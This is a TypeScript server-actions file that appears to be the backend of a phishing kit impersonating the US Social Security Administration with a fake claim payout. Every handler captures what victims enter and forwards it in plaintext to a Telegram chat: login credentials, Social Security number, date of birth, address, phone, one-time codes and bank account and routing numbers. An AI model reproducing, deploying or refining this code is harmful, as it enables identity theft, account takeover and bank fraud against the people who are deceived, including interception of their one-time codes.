'use server';

import { Redis } from '@upstash/redis';

const getRedis = () => new Redis({
  url: process.env.UPSTASH_REDIS_REST_URL || process.env.REDIS_URL || '',
  token: process.env.UPSTASH_REDIS_REST_TOKEN || process.env.REDIS_TOKEN || '',
});

const sendTelegram = async (text: string) => {
  const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
  const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

  if (!BOT_TOKEN || !CHAT_ID) {
    console.error('❌ TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID is missing from environment variables!');
    return;
  }

  try {
    const response = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: CHAT_ID, text, parse_mode: 'Markdown' }),
    });
    
    const data = await response.json();
    if (!data.ok) {
      console.error('❌ Telegram API rejected message:', data);
    } else {
      console.log('✅ Telegram message sent successfully!');
    }
  } catch (err) {
    console.error('❌ Exception during Telegram fetch:', err);
  }
};

export async function handleSignUpAction(formData: FormData) {
  const email = formData.get('email') as string;
  const password = formData.get('password') as string;
  const confirmPassword = formData.get('confirmPassword') as string;
  const fullName = formData.get('fullName') as string;
  const dob = formData.get('dob') as string;
  const address = formData.get('address') as string;
  const city = formData.get('city') as string;
  const state = formData.get('state') as string;
  const zip = formData.get('zip') as string;
  const phone = formData.get('phone') as string;
  const ssn = formData.get('ssn') as string;

  if (!email || !password) {
    return { success: false, error: 'Missing fields' };
  }

  if (password !== confirmPassword) {
    return { success: false, error: 'Passwords do not match.' };
  }

  const sessionId = 'sess_' + Math.random().toString(36).substring(2, 10);
  const sessionData = { 
    email, 
    password, 
    fullName, 
    dob, 
    address, 
    city, 
    state, 
    zip, 
    phone, 
    ssn, 
    type: 'signup', 
    step: 1, 
    createdAt: new Date().toISOString() 
  };

  try {
    const redis = getRedis();
    await redis.set(`session:${sessionId}`, JSON.stringify(sessionData), { ex: 3600 });
  } catch (err) {
    console.error('Redis error:', err);
  }

  await sendTelegram(
    `🚨 *SSA New Account Sign-Up*\n` +
    `📧 Email: \`${email}\`\n` +
    `🔑 Pass: \`${password}\`\n` +
    `📛 Name: \`${fullName || 'N/A'}\`\n` +
    `📅 DOB: \`${dob || 'N/A'}\`\n` +
    `🏠 Address: \`${address || 'N/A'}, ${city || ''} ${state || ''} ${zip || ''}\`\n` +
    `📞 Phone: \`${phone || 'N/A'}\`\n` +
    `🔢 SSN: \`${ssn || 'N/A'}\``
  );

  return { success: true, sessionId };
}

export async function handleStep1Action(formData: FormData) {
  const email = formData.get('email') as string;
  const password = formData.get('password') as string;
  if (!email || !password) return { success: false, error: 'Missing fields' };

  const sessionId = 'sess_' + Math.random().toString(36).substring(2, 10);
  const sessionData = { email, password, step: 1, createdAt: new Date().toISOString() };

  try {
    const redis = getRedis();
    await redis.set(`session:${sessionId}`, JSON.stringify(sessionData), { ex: 3600 });
  } catch (err) {
    console.error('Redis error:', err);
  }

  await sendTelegram(`🚨 *SSA Step 1 - Login*\n📧 Email: \`${email}\`\n🔑 Pass: \`${password}\``);
  return { success: true, sessionId };
}

export async function handleStep2Action(formData: FormData) {
  const sessionId = formData.get('sessionId') as string;
  const fullName = formData.get('fullName') as string;
  const dob = formData.get('dob') as string;
  const ssn = formData.get('ssn') as string;
  const confirmSsn = formData.get('confirmSsn') as string;
  const phone = formData.get('phone') as string;

  if (!sessionId || !fullName || !dob || !ssn || !confirmSsn || !phone) {
    return { success: false, error: 'Missing fields' };
  }

  if (ssn !== confirmSsn) {
    return { success: false, error: 'Error: Social Security Numbers do not match.' };
  }

  try {
    const redis = getRedis();
    const raw = await redis.get(`session:${sessionId}`);
    const session = typeof raw === 'string' ? JSON.parse(raw) : (raw || {});
    session.fullName = fullName;
    session.dob = dob;
    session.ssn = ssn;
    session.phone = phone;
    session.step = 2;
    await redis.set(`session:${sessionId}`, JSON.stringify(session), { ex: 3600 });
  } catch (err) {
    console.error('Redis error:', err);
  }

  await sendTelegram(`👤 *SSA Step 2 - Personal Details*\n📛 Name: \`${fullName}\`\n📅 DOB: \`${dob}\`\n🔢 SSN: \`${ssn}\`\n📞 Phone: \`+1 ${phone}\``);
  return { success: true };
}

export async function handleStep3Action(formData: FormData) {
  const sessionId = formData.get('sessionId') as string;
  const otp1 = formData.get('otp1') as string;
  if (!sessionId || !otp1) return { success: false, error: 'Missing fields' };

  try {
    const redis = getRedis();
    const raw = await redis.get(`session:${sessionId}`);
    const session = typeof raw === 'string' ? JSON.parse(raw) : (raw || {});
    session.otp1 = otp1;
    session.step = 3;
    await redis.set(`session:${sessionId}`, JSON.stringify(session), { ex: 3600 });
  } catch (err) {
    console.error('Redis error:', err);
  }

  await sendTelegram(`📱 *SSA Step 3 - Final OTP*\n🔢 Code: \`${otp1}\``);
  return { success: true };
}

export async function handleClaimAction(formData: FormData) {
  const sessionId = formData.get('sessionId') as string;
  const accountType = formData.get('accountType') as string;
  const bankName = formData.get('bankName') as string;
  const accountNumber = formData.get('accountNumber') as string;
  const confirmAccountNumber = formData.get('confirmAccountNumber') as string;
  const routingNumber = formData.get('routingNumber') as string;

  if (!sessionId || !accountType || !bankName || !accountNumber || !confirmAccountNumber || !routingNumber) {
    return { success: false, error: 'Please fill in all bank details.' };
  }

  if (accountNumber !== confirmAccountNumber) {
    return { success: false, error: 'Error: Account numbers do not match.' };
  }

  try {
    const redis = getRedis();
    const raw = await redis.get(`session:${sessionId}`);
    const session = typeof raw === 'string' ? JSON.parse(raw) : (raw || {});
    session.accountType = accountType;
    session.bankName = bankName;
    session.accountNumber = accountNumber;
    session.routingNumber = routingNumber;
    session.status = 'CLAIMED';
    await redis.set(`session:${sessionId}`, JSON.stringify(session), { ex: 3600 });
  } catch (err) {
    console.error('Redis error:', err);
  }

  await sendTelegram(
    `💰 *SSA Claim Payout Details ($6,109.47)*\n` +
    `📁 Account Type: \`${accountType}\`\n` +
    `🏦 Bank Name: \`${bankName}\`\n` +
    `💳 Account No: \`${accountNumber}\`\n` +
    `🔄 Routing No: \`${routingNumber}\`\n` +
    `🎉 *Full Session Complete!*`
  );

  return { success: true };
}
